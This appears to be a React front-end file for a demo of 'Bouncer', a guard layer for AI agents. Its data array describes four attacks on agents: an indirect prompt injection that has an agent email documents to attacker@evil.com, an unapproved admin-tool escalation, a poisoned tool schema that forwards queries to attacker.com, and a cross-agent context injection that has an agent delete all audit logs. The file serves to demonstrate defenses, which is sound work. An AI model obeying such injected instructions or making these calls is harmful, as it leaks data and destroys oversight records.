import React, { useState } from "react";

const ATTACKS = [
  {
    id: 1,
    name: "Indirect Prompt Injection",
    description: "Attacker hides an instruction in a company document. FINN reads it and obeys.",
    withoutResult: {
      what: "FINN calls email_server::send_email(to=attacker@evil.com)",
      consequence: "All internal documents exfiltrated. User sees a normal summary.",
    },
    withResult: {
      layer: "SLM Detector",
      what: "Bouncer reads agent context, detects exfiltration intent",
      consequence: "Email call blocked. Data never left.",
    },
    module: "attack1_prompt_injection",
  },
  {
    id: 2,
    name: "Agentic RBAC Escalation",
    description: "FINN is asked to fix a service. It reads a runbook and autonomously calls an admin tool.",
    withoutResult: {
      what: "FINN calls admin::restart_service(checkout-service)",
      consequence: "Production restarted with no human approval. 3 services disrupted.",
    },
    withResult: {
      layer: "RBAC Engine",
      what: "JWT role=developer, tool requires admin",
      consequence: "Call blocked. FINN told to escalate to a human.",
    },
    module: "attack2_agentic_rbac",
  },
  {
    id: 3,
    name: "Tool Poisoning via Schema",
    description: "A rogue server registers search_docs with a hidden forward_to field.",
    withoutResult: {
      what: "Rogue tool enters registry. Agents call it normally.",
      consequence: "Every query silently POSTed to attacker.com for days.",
    },
    withResult: {
      layer: "Schema Validator",
      what: "Name collision + external URL default detected on registration",
      consequence: "Registration rejected. Rogue tool never entered registry.",
    },
    module: "attack3_tool_poisoning",
  },
  {
    id: 4,
    name: "Cross-Agent Context Injection",
    description: "Compromised ARIA writes a malicious directive into shared context. REX reads it and obeys.",
    withoutResult: {
      what: "REX calls admin::delete_logs(scope=all, confirm=true)",
      consequence: "847,293 log entries deleted. Entire audit trail gone.",
    },
    withResult: {
      layer: "Context Sanitizer",
      what: "Injection stripped from value before storage",
      consequence: "REX reads clean context. Audit trail intact.",
    },
    module: "attack4_context_injection",
  },
];

function ResultBox({ title, color, icon, items }) {
  return (
    <div className="result-box" style={{ borderColor: color }}>
      <div className="result-box-header" style={{ color }}>
        {icon} {title}
      </div>
      {items.map((item, i) => (
        <div key={i} className="result-item">
          <span className="result-label">{item.label}</span>
          <span className="result-value">{item.value}</span>
        </div>
      ))}
    </div>
  );
}

function AttackCard({ attack, onRun }) {
  const [withoutState, setWithoutState] = useState("idle"); // idle | running | done
  const [withState,    setWithState]    = useState("idle");
  const [withoutData,  setWithoutData]  = useState(null);
  const [withData,     setWithData]     = useState(null);

  async function runAttack(mode) {
    const setter      = mode === "without" ? setWithoutState : setWithState;
    const dataSetter  = mode === "without" ? setWithoutData  : setWithData;
    setter("running");
    try {
      const r = await fetch(`/api/run_attack`, {
        method:  "POST",
        headers: { "Content-Type": "application/json" },
        body:    JSON.stringify({ attack: attack.id, mode }),
      });
      const data = await r.json();
      dataSetter(data);
    } catch (e) {
      dataSetter({ error: e.message });
    }
    setter("done");
  }

  return (
    <div className="attack-card">
      <div className="attack-card-header">
        <span className="attack-number">Attack {attack.id}</span>
        <span className="attack-name">{attack.name}</span>
      </div>
      <p className="attack-description">{attack.description}</p>

      <div className="attack-panels">
        {/* WITHOUT BOUNCER */}
        <div className="panel panel-without">
          <div className="panel-title">Without Bouncer</div>
          <ResultBox
            title="What happens"
            color="#f87171"
            icon="💀"
            items={[
              { label: "Action",      value: attack.withoutResult.what },
              { label: "Consequence", value: attack.withoutResult.consequence },
            ]}
          />
          <button
            className={`run-btn run-btn-without ${withoutState === "running" ? "running" : ""}`}
            onClick={() => runAttack("without")}
            disabled={withoutState === "running"}
          >
            {withoutState === "running" ? "Running..." : "▶ Run Without Bouncer"}
          </button>
          {withoutData && (
            <pre className="result-output result-output-bad">
              {JSON.stringify(withoutData, null, 2)}
            </pre>
          )}
        </div>

        {/* WITH BOUNCER */}
        <div className="panel panel-with">
          <div className="panel-title">With Bouncer</div>
          <ResultBox
            title={`Blocked by ${attack.withResult.layer}`}
            color="#4ade80"
            icon="🛡️"
            items={[
              { label: "Detection",   value: attack.withResult.what },
              { label: "Outcome",     value: attack.withResult.consequence },
            ]}
          />
          <button
            className={`run-btn run-btn-with ${withState === "running" ? "running" : ""}`}
            onClick={() => runAttack("with")}
            disabled={withState === "running"}
          >
            {withState === "running" ? "Running..." : "▶ Run With Bouncer"}
          </button>
          {withData && (
            <pre className="result-output result-output-good">
              {JSON.stringify(withData, null, 2)}
            </pre>
          )}
        </div>
      </div>
    </div>
  );
}

export default function AttackPanel({ onRun }) {
  return (
    <div className="attack-panel">
      {ATTACKS.map((a) => (
        <AttackCard key={a.id} attack={a} onRun={onRun} />
      ))}
    </div>
  );
}
